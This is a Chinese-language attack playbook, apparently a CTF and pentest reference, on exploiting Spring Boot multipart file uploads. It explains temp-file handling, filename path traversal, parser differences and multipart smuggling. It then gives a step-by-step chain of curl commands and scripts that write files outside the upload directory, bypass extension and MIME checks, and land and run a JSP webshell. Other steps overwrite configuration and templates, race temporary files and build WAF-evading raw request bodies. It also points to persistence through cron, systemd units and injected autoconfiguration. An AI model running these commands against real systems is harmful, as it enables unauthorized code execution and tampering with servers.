---
title: Spring Boot Multipart 上传解析安全（临时文件、路径穿越与解析差异）
categories: ["web"]
topics: ["MultipartFile 临时文件", "filename 路径穿越", "multipart/form-data 走私", "Leader/Struts 解析差异", "StandardServletMultipartResolver"]
signals: ["multipartfile", "上传", "filename=\"", "临时文件", "Tomcat Upload", "boundary"]
load_when: 遇到 Spring Boot 文件上传接口，需要判断临时文件位置、filename 穿越、Content-Type 欺骗或 multipart 解析器差异时
---

# Spring Boot Multipart 上传解析安全（临时文件、路径穿越与解析差异）

> **适用版本**：Spring Boot 2.x / 3.x；Servlet 3.1+ 容器（Tomcat / Jetty / Undertow）；Spring Framework 4.3–6.x
> **最后更新**：2026-12-06
> **覆盖**：MultipartFile 临时文件与竞态、filename 路径穿越、Content-Type 与 boundary 解析差异、multipart/form-data 走私、覆盖写与配置污染、StandardServletMultipartResolver 配置
> **参考**：Servlet 3.1 规范、Spring 文档、Tomcat 源码、CVE-2023-42795 类漏洞

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：接口签名出现 `@RequestParam("file") MultipartFile file`、`MultipartFile[] files`、`@RequestPart`，或 `application.properties` 里配了 `spring.servlet.multipart.location`。第二信号：上传成功后返回文件路径、下载接口用 `filename` 直接拼 `Paths.get(base, filename)`——这是穿越的直接抓手。

5 分钟命令清单：

```bash
# 1. 指纹：是否 Spring + 哪个容器
curl -s -i "http://target/" | grep -i -E "server:|x-application-context"
curl -s "http://target/actuator/env" | grep -o '"spring.servlet.multipart[^"]*":"[^"]*"' | head

# 2. 探测上传点
curl -s -i -F "file=@/etc/hostname" "http://target/upload" | head -20
curl -s -i -F "file=@/etc/hostname;filename=../../tmp/p.txt" "http://target/upload" | head -20

# 3. 探测临时目录 (Tomcat 默认在 $CATALINA_BASE/work/Tomcat/localhost/ROOT/ 或 java.io.tmpdir)
curl -s "http://target/../../../../tmp/" -o /dev/null -w "%{http_code}\n"

# 4. 探测大小限制（区分 413 与业务错误）
head -c 2000000 /dev/zero > /tmp/big.bin
curl -s -i -F "file=@/tmp/big.bin" "http://target/upload" | head -5
```

| 现象 | 推断 |
| --- | --- |
| 上传返回 200 但响应里无路径 | 可能存内存/临时文件后丢弃，重点看后续解析 |
| `filename=../../x` 返回 200 且能访问 `x` | 存在路径穿越写 |
| 大小限制触发 `MaxUploadSizeExceededException` 堆栈 | 用了 Spring 的 multipart 配置，可读 `location` |
| 上传后立刻 500 且报 `NoSuchFileException` | 临时文件被清理后业务仍引用 → 竞态面 |
| 同一请求两个 `Content-Type: multipart/form-data` 头 | 解析器取值不一致 → 走私面 |
| 传入 `Content-Type: text/plain` 但仍能取到 file | 解析器忽略 part 的 Content-Type，只信 boundary |

## 核心知识点

### MultipartFile 临时文件位置与竞态

Spring 的 `MultipartFile` 有两类实现：

- `StandardMultipartHttpServletRequest.StandardMultipartFile`：包装 Servlet 3.0 的 `Part`，真实数据在容器管理的临时文件里（Tomcat 在 `javax.servlet.context.tempdir` 下，默认 `$CATALINA_BASE/work/Tomcat/localhost/<context>/`，文件名形如 `upload_<uuid>_<random>.tmp`）。
- `CommonsMultipartFile`：`commons-fileupload` 实现，临时文件写到 `DiskFileItemFactory` 的 `repository`，默认 `java.io.tmpdir`。

竞态点在于：容器把 part 写到磁盘后，**在请求结束（或 `Part.delete()`）时删除临时文件**。如果业务代码把 `MultipartFile` 存进 session、缓存或异步队列，后续读取时文件可能已被删除，抛 `FileNotFoundException`。反向利用：如果攻击者能预测临时文件名（Tomcat 的 `upload_` 前缀 + 时间戳），可在窗口期内让服务端把该路径当作用户可控路径处理（如作为解压目标、模板路径），形成 TOCTOU。

**已验证**：Tomcat 10 下 `Part` 临时文件位于 `work/Tomcat/localhost/ROOT/upload_*.tmp`，请求结束后自动删除。
**需实测**：Spring Boot 3.x + Undertow 下临时文件位置（Undertow 用 `io.undertow.server.handlers.form` 的内存/临时策略，`max-entity-size` 与 `file-size-threshold` 决定落盘）。

### filename 路径穿越

三类编码载体：

1. **`Content-Disposition: form-data; name="file"; filename="../../evil.jsp"`** —— 标准位置。Spring 的 `MultipartFile.getOriginalFilename()` 返回未净化的原始值；业务若直接 `new File(uploadDir, name)` 就穿越。
2. **`filename*=`（RFC 5987）** —— `filename*=UTF-8''..%2F..%2Fevil.jsp`，部分解析器优先取 `filename*`，且解码后含 `/`。
3. **双写/编码绕过** —— `..%2f..%2f`、`....//....//`、`..\..\`（Windows）、`%c0%ae%c0%ae/`（UTF-8 超长编码）。规范要求 `/` 与 `\` 都视为分隔符，但实现常只过滤 `/`。

关键 API 行为差异：

| API | 是否净化 | 说明 |
| --- | --- | --- |
| `MultipartFile.getOriginalFilename()` | 否 | 原样返回，含 `../` 与 `\` |
| `MultipartFile.getName()` | 否 | 返回 form 的 `name` 属性，不是文件名 |
| `Part.getSubmittedFileName()` | 部分 | Servlet 3.1 规范要求只返回最后一段，但 Tomcat 早版本未完全遵守（**需核实**） |
| `Paths.get(base, filename).normalize()` | 是 | 归一化后仍需 `startsWith(base)` 校验，否则 `../../` 仍可逃出 |
| `File.getName()` | 是 | 只取最后一段，但拿到之前拼接已完成 |

### Content-Type 与边界解析差异

multipart 请求的解析依赖 `Content-Type: multipart/form-data; boundary=xxx` 里的 `boundary`，而**part 自身的 `Content-Type` 头被大多数 Spring 代码忽略**：`MultipartFile.getContentType()` 只是回显，不影响 `transferTo`。

差异点：

- **part 头顺序**：`name` 必须在 `filename` 前。Tomcat 的 `HttpParser` 若先见 `filename` 未见 `name`，该 part 可能被丢弃或 name 为空。
- **`filename=""`**：Tomcat 会把它当普通字段（非文件）；Spring 侧 `getOriginalFilename()` 返回空串。业务若 `if (name == null)` 判空就漏掉。
- **无 `filename` 的 part**：即使 part 有 `Content-Type: application/octet-stream`，也不会成为 `MultipartFile`，而是普通 `getParameter`。
- **boundary 含特殊字符**：规范要求 boundary 是 1–70 字符的 `bcharsnospace`，含 `"` 时 Tomcat 会截断，造成**边界洞穿**：攻击者可构造使解析器把后续内容当成新 part 的请求体，绕过前端校验。
- **CRLF 怪癖**：boundary 前必须 `\r\n--`，只 `\n--` 时 Tomcat 可能仍接受（宽松解析），Jetty 严格拒绝。

### multipart/form-data 走私

当链路上有代理（Nginx/HAProxy）与后端（Tomcat）对 multipart 边界理解不一致时，可走私请求。典型手法：

```
POST /upload HTTP/1.1
Content-Type: multipart/form-data; boundary=x
Content-Length: <P>

--x
Content-Disposition: form-data; name="a"

1
--x
Content-Disposition: form-data; name="b"
Content-Type: multipart/form-data; boundary=y

--y
Content-Disposition: form-data; name="file"; filename="shell.jsp"

<%@ page ... %>
--y--
--x--
```

若前端只做粗粒度 WAF 检查（看第一个 part），后端按内层 boundary 再嵌套解析，可实现**过滤器绕过**。更常见的是 `Content-Length` 与 `Transfer-Encoding: chunked` 冲突的 CL.TE / TE.CL 走私，multipart 只是载荷容器。

**仅推测**：Spring 的 `StandardServletMultipartResolver` 本身不做嵌套解析，走私能否生效取决于代理层与容器层的 `maxRequestParts` / `maxFileSize` 差异，需按实际链路测试。

### 覆盖写与配置文件污染

三类目标：

1. **覆盖应用配置**：上传到 `application.properties` / `application.yml` 所在目录（`classpath:/` 对应 `target/classes/` 或 jar 内不可写，但外置配置目录可写），写 `spring.main.banner-mode=off` 之类无害项先验证可写性。
2. **覆盖模板**：`templates/` 或 `static/` 下写 `.html`，若模板引擎开了缓存需重启，但静态资源立即生效 → 直接拿 webshell。
3. **覆盖启动脚本/依赖**：写 `*.jar` 或 `lib/` 下文件，需重启触发；写 `cron`/`systemd` 单元文件（若有权限）。

关键判断：`spring.servlet.multipart.location` 配置的目录**会成为 `Part` 的临时落盘目录**，若该目录与静态资源目录重叠，临时文件可能被直接访问（含未清理的旧文件）。

### StandardServletMultipartResolver 配置

Spring Boot 默认使用 `StandardServletMultipartResolver`（Servlet 3.0 原生），只要 `spring.servlet.multipart.enabled=true`（默认）。配置项：

| 配置键 | 默认 | 安全含义 |
| --- | --- | --- |
| `spring.servlet.multipart.enabled` | true | 关闭后 `MultipartFile` 全部失效，改用 `request.getParameter` |
| `spring.servlet.multipart.location` | 空（用容器 tempdir） | 显式指定落盘目录，**可预测路径** |
| `spring.servlet.multipart.max-file-size` | 1MB | 超限抛 `MaxUploadSizeExceededException` |
| `spring.servlet.multipart.max-request-size` | 10MB | 整请求上限 |
| `spring.servlet.multipart.file-size-threshold` | 0 | 超过该值才落盘，0 表示全部落盘 |
| `spring.servlet.multipart.resolve-lazily` | false | true 时延迟解析，异常延后到首次访问 `MultipartFile` |

`resolve-lazily=true` 是重要差异：解析异常不会在 filter 阶段抛，而是在控制器里抛，WAF/全局异常处理器可能漏掉。同时它让 `MaxUploadSizeExceededException` 的出现时机变化，影响基于状态码的探测。

## 攻击链与解题流程

### Step 1 指纹与上传点确认

**目的**：确定容器、是否启用 multipart、上传接口位置。
**命令**：

```bash
curl -s -i "http://target/" | grep -i -E "^server:|x-application-context"
curl -s "http://target/actuator/env" | jq '.. | objects | with_entries(select(.key|test("multipart")))' 2>/dev/null
curl -s -i -X OPTIONS "http://target/upload" | head -15
curl -s -i -F "file=@/etc/hostname" "http://target/upload" | head -20
```

**前提**：能访问应用与（可选）actuator。
**失败分支**：actuator 未开放 → 从错误页堆栈的包名判断容器（`org.apache.catalina` vs `io.undertow`）；上传点未知 → 爬前端 JS 找 `FormData` 与 `/api/*/upload` 路径。

### Step 2 探测 filename 处理逻辑

**目的**：判断服务端是否净化 `getOriginalFilename()`。
**命令**：

```bash
# 2a. 基础穿越
curl -s -i -F 'file=@/etc/hostname;filename=../../../../tmp/ctf_probe.txt' "http://target/upload"
curl -s -i "http://target/../../../../tmp/ctf_probe.txt" -o /dev/null -w "%{http_code}\n"

# 2b. 反斜杠与编码
curl -s -i -F 'file=@/etc/hostname;filename=..\..\..\..\tmp\ctf2.txt' "http://target/upload"
curl -s -i -F 'file=@/etc/hostname;filename=%2e%2e%2f%2e%2e%2ftmp%2fctf3.txt' "http://target/upload"

# 2c. filename* (RFC 5987)
curl -s -i -H 'Content-Type: multipart/form-data; boundary=----x' \
  --data-binary $'------x\r\nContent-Disposition: form-data; name="file"; filename*=UTF-8\'\'..%2F..%2Ftmp%2Fctf4.txt\r\nContent-Type: text/plain\r\n\r\npwn\r\n------x--\r\n' \
  "http://target/upload"
```

**前提**：Step 1 找到上传点且返回可观测（200/路径/错误）。
**失败分支**：全部 400 → 有白名单校验（扩展名/大小/MIME），转 Step 3 测绕过；返回 200 但无文件 → 存内存或对象存储，转查下载接口的路径拼接。

### Step 3 绕过扩展名与内容校验

**目的**：让 webshell 落地并可执行。
**命令**：

```bash
# 3a. 双扩展名 / 大小写 / 尾随点
for n in shell.jsp.jpg shell.JSP shell.jsp. shell.jsp%00.jpg shell.jsp::$DATA; do
  curl -s -o /dev/null -w "$n -> %{http_code}\n" -F "file=@shell.jsp;filename=$n" "http://target/upload"
done

# 3b. MIME 欺骗（只改 part 的 Content-Type）
curl -s -F 'file=@shell.jsp;type=image/png;filename=shell.jsp' "http://target/upload"

# 3c. 内容头伪造（magic bytes）
printf 'GIF89a' > /tmp/g.gif; cat shell.jsp >> /tmp/g.gif
curl -s -F 'file=@/tmp/g.gif;filename=shell.jsp' "http://target/upload"
```

**前提**：Step 2 确认存在写文件行为。
**失败分支**：`%00` 被拒（Java 的 `File` 不接受 NUL，会抛 `InvalidPathException`，别指望它）→ 改用 `.jsp;.jpg`（Tomcat 旧版分号截断，**需核实**是否仍有效）；`.jsp::$DATA` 仅 NTFS（Java 不支持，别用）→ 转向覆盖配置或模板。

### Step 4 临时文件竞态与覆盖写

**目的**：在临时文件被删除前利用它，或覆盖关键文件。
**命令**：

```bash
# 4a. 若已知临时目录可写，尝试覆盖 application.properties（先存证原内容）
curl -s "http://target/../../../../app/application.properties" -o /tmp/orig.properties
curl -s -i -F 'file=@payload.properties;filename=../../../../app/application.properties' "http://target/upload"

# 4b. 覆盖静态目录拿 webshell
curl -s -i -F 'file=@shell.jsp;filename=../../../../app/static/x.jsp' "http://target/upload"
curl -s "http://target/x.jsp?cmd=id"

# 4c. 竞态：先上传大文件拖住请求，另一线程抢读临时文件
( curl -s -F "file=@/tmp/big.bin" "http://target/upload" >/dev/null & )
for i in $(seq 1 200); do
  curl -s -o /dev/null -w "%{http_code} " "http://target/../../../../tmp/upload_$i.tmp"
done
```

**前提**：已知应用部署路径（从错误页堆栈、`actuator/info`、`System.getProperty("user.dir")` 推断）。
**失败分支**：路径猜错 → 用 SSRF/文件读取漏洞先读 `application.properties` 拿 `logging.file.path` 反推根目录；静态目录不可写 → 转向 `templates/` 覆盖（注意 Thymeleaf 缓存）或 `META-INF/`。

### Step 5 验证与取证

**目的**：确认写入生效且不影响服务，留存证据。
**命令**：

```bash
# 确认 shell 可执行
curl -s "http://target/x.jsp?cmd=id"
# 确认配置覆盖是否被加载（重启后）
curl -s -i "http://target/" | head -5
# 记录时间戳与哈希做取证
sha256sum shell.jsp; date -u
```

**前提**：Step 4 写入成功。
**失败分支**：静态资源 404 → 检查 `spring.mvc.static-path-pattern` 与 `spring.web.resources.static-locations`；配置覆盖无效果 → 需重启，或 Spring Boot 只读 jar 内 `application.properties`（外置目录优先级更高，需确认 `spring.config.additional-location`）。

## 常见变体与绕过

- **CommonsMultipartResolver**：显式配置 `CommonsMultipartResolver` 时，`DiskFileItemFactory` 的 `repository` 决定临时文件；`fileUpload.setFileSizeMax` 与 Spring 的 `maxUploadSize` 需分别配置，任一处放宽都会成为绕过点。
- **Jetty / Undertow 差异**：Jetty 严格按 RFC 解析，`\n` 单独作行尾会被拒；Undertow 的 `max-parameters` 与 `max-file-size` 独立配置，超限行为是丢弃而非 413。
- **Spring WebFlux**：`FilePart` 的 `filename()` 返回 `FilePart.filename()`，同样不净化；`transferTo(Path)` 若目标路径来自用户输入则穿越。Reactive 栈下 `DataBufferUtils` 的内存溢出面不同。
- **`MultipartFile.transferTo(File)` 的两次调用**：Tomcat 下第二次调用抛 `IllegalStateException`（part 已被 move），业务若捕获后 fallback 到 `FileCopyUtils` 可能重写文件。
- **Zip Slip 串联**：上传 zip 后解压，`ZipEntry.getName()` 含 `../` → 与 filename 穿越同源，但常被忽略（见另一篇归档）。
- **覆盖 `MANIFEST.MF` / `spring.factories`**：若应用以 exploded 方式部署且可写 `BOOT-INF/`，可植入自动配置类，重启即 RCE。
- **`filename` 含 `;`**：`shell.jsp;.jpg` 在部分容器被截断，Tomcat 已修复，需按版本测试。
- **超长 filename**：超过容器限制（Tomcat 的 `maxHttpHeaderSize`）时请求被 400，但某些代理会截断，造成前后端文件名不一致。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 说明 |
| --- | --- | --- |
| Spring Boot | 2.7.x / 3.2.x | 默认 `StandardServletMultipartResolver` |
| Tomcat | 9.x / 10.x | 临时目录 `work/Tomcat/localhost/<ctx>/` |
| Jetty | 11/12 | 严格 RFC 解析 |
| Undertow | 2.3.x | 独立 file-size 配置 |
| commons-fileupload | 1.3–1.5 | 1.3 存在 DoS，1.5 修了部分 |
| curl | 7.84+ | `-F name=@file;filename=` 语法 |
| Python requests-toolbelt | 0.10+ | 自定义 multipart body |

### 模板 1：filename 穿越批量探测

```bash
#!/usr/bin/env bash
# multipart_traversal_probe.sh
# 用法: ./multipart_traversal_probe.sh http://target/upload
set -u
URL="${1:?usage: $0 <upload-url>}"
TMPF=$(mktemp); echo "CTF_PROBE_$(date +%s)" > "$TMPF"
NAMES=(
  '../../../../tmp/ctf_probe.txt'
  '..\..\..\..\tmp\ctf_probe.txt'
  '....//....//tmp/ctf_probe.txt'
  '%2e%2e%2f%2e%2e%2ftmp%2fctf_probe.txt'
  '..%252f..%252ftmp%252fctf_probe.txt'
  'a/../../../../tmp/ctf_probe.txt'
)

for n in "${NAMES[@]}"; do
  printf '[>] filename=%s\n' "$n"
  curl -s -o /tmp/_resp -w '    http=%{http_code} size=%{size_download}\n' \
       -F "file=@${TMPF};filename=${n}" "$URL"
  head -c 200 /tmp/_resp; echo
done

echo '[*] 回读尝试'
curl -s -o /dev/null -w '    /../../../../tmp/ctf_probe.txt -> %{http_code}\n' \
     "${URL%/upload}/../../../../tmp/ctf_probe.txt"
rm -f "$TMPF"
```

### 模板 2：自定义 multipart body 构造（绕 WAF / 双 boundary）

```python
#!/usr/bin/env python3
# raw_multipart.py — 手工拼 multipart，可控 boundary、头顺序、filename*
import sys, requests

URL = sys.argv[1] if len(sys.argv) > 1 else "http://target/upload"
MODE = sys.argv[2] if len(sys.argv) > 2 else "filename_star"

B = "----WebKitFormBoundaryAAAABBBB"
CRLF = b"\r\n"

def build():
    if MODE == "filename_star":
        parts = [
            b"--" + B.encode() + CRLF,
            b'Content-Disposition: form-data; name="file"; '
            b"filename*=UTF-8''..%2F..%2Ftmp%2Fstar.txt" + CRLF,
            b"Content-Type: text/plain" + CRLF + CRLF,
            b"STAR_PAYLOAD" + CRLF,
        ]
    elif MODE == "filename_first":
        # name 在 filename 之后，测试解析器是否丢弃该 part
        parts = [
            b"--" + B.encode() + CRLF,
            b'Content-Disposition: form-data; filename="shell.jsp"; name="file"' + CRLF,
            b"Content-Type: application/octet-stream" + CRLF + CRLF,
            b"<% out.print(7*7); %>" + CRLF,
        ]
    elif MODE == "no_filename":
        # 无 filename 但声明为 octet-stream，测试是否走 getParameter
        parts = [
            b"--" + B.encode() + CRLF,
            b'Content-Disposition: form-data; name="file"' + CRLF,
            b"Content-Type: application/octet-stream" + CRLF + CRLF,
            b"NOPE" + CRLF,
        ]
    elif MODE == "empty_filename":
        parts = [
            b"--" + B.encode() + CRLF,
            b'Content-Disposition: form-data; name="file"; filename=""' + CRLF,
            b"Content-Type: text/plain" + CRLF + CRLF,
            b"EMPTYNAME" + CRLF,
        ]
    else:
        raise SystemExit("mode: filename_star|filename_first|no_filename|empty_filename")
    return b"".join(parts) + b"--" + B.encode() + b"--" + CRLF

body = build()
r = requests.post(
    URL,
    data=body,
    headers={"Content-Type": f"multipart/form-data; boundary={B}"},
    timeout=15,
)
print("status:", r.status_code)
print("len   :", len(r.content))
print(r.text[:800])
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为 `getOriginalFilename()` 已净化 | 传 `../../x` 后找不到文件，但返回 200 | 在读文件接口打同路径；或用 `filename=\\..\\..\\x` 对比 |
| 用 `%00` 截断扩展名 | 服务端 500 `InvalidPathException`（Java 不支持 NUL） | 改用 `;.jpg` 或双扩展名，观察落盘实际文件名 |
| 忘记 part 头里 `name` 必须在前 | 自定义 body 后服务端收不到 `MultipartFile` | 交换顺序对比：`name` 在前能收，`filename` 在前收不到 |
| 误判 `Part.getSubmittedFileName()` 已净化 | 某些 Tomcat 版本仍返回完整路径 | 用 `filename=../../a.txt` 上传后看落盘位置，不依赖文档 |
| 413 与业务错误混淆 | 大文件返回 200 但内容为空 | 对比 `MaxUploadSizeExceededException` 堆栈；用小文件正常上传做基线 |
| 竞态窗口太短以为无漏洞 | 抢读临时文件全部 404 | 上传 10MB+ 文件拖长时间；或同时开多线程上传/读取 |
| `resolve-lazily=true` 导致异常位置变化 | 预期在 filter 阶段被拦，实际进到了控制器 | 看异常抛出点；配置里查 `spring.servlet.multipart.resolve-lazily` |
| 覆盖 `application.properties` 后以为立即生效 | 文件内容已变但行为不变 | Spring Boot 配置在启动时加载，需重启或 `@RefreshScope` + actuator/refresh |
| 在 jar 部署下尝试写 `BOOT-INF/` | 写入失败或重启后被覆盖 | 确认是 exploded 部署（存在 `classes/` 目录）还是 fat jar |

## 进阶方向

- **TOCTOU 精确定位**：结合 `inotifywait`（Linux）或 `ReadDirectoryChangesW` 监控临时目录，抓取 `upload_*.tmp` 的创建/删除时刻，构造稳定的竞态窗口。
- **解析器模糊测试**：用 `multipart` 库（如 Go 的 `mime/multipart`、Python 的 `email.parser`）对同一 body 做解析，找与 Tomcat 的差异点，用于走私构造。
- **覆盖写目标扩展**：`logback-spring.xml`（可触发 JNDI 或文件写入）、`banner.txt`、`spring.factories`、`META-INF/spring/org.springframework.boot.autoconfigure.AutoConfiguration.imports`。
- **内存马**：Servlet 3.0 的 `ServletContainerInitializer` + 上传 jar 到 classpath，重启即注册恶意 Filter。
- **云存储签名上传**：绕过应用直传对象存储时，`Content-Disposition` 与 `x-amz-acl` 可被滥用；注意 `filename` 在 CDN 回源时的二次解码。
- **Spring WebFlux 内存耗尽**：`FilePart` 在 `max-in-memory-size` 之下的缓冲策略差异，可构造 OOM（仅推测）。

## 参考来源

1. Jakarta Servlet Specification 6.0 — Multipart — https://jakarta.ee/specifications/servlet/6.0/（访问于 2026-12-06）
2. Spring Framework Reference — Multipart Resolver — https://docs.spring.io/spring-framework/reference/web/webmvc/mvc-servlet/multipart.html（访问于 2026-12-06）
3. Spring Boot Reference — Common Application Properties (multipart) — https://docs.spring.io/spring-boot/appendix/application-properties/index.html（访问于 2026-12-06）
4. Apache Tomcat — Class HttpParser / Part 实现 — https://github.com/apache/tomcat（访问于 2026-12-06）
5. RFC 7578 — Returning Values from Forms: multipart/form-data — https://www.rfc-editor.org/rfc/rfc7578（访问于 2026-12-06）
6. RFC 5987 — Character Set and Language Encoding for HTTP Header Field Parameters — https://www.rfc-editor.org/rfc/rfc5987（访问于 2026-12-06）
7. OWASP — Unrestricted File Upload — https://owasp.org/www-community/vulnerabilities/Unrestricted_File_Upload（访问于 2026-12-06）
8. PortSwigger — HTTP Request Smuggling — https://portswigger.net/web-security/request-smuggling（访问于 2026-12-06）
9. CVE-2023-42795 — Apache Tomcat Information Disclosure / cleanup — https://tomcat.apache.org/security-10.html（访问于 2026-12-06）
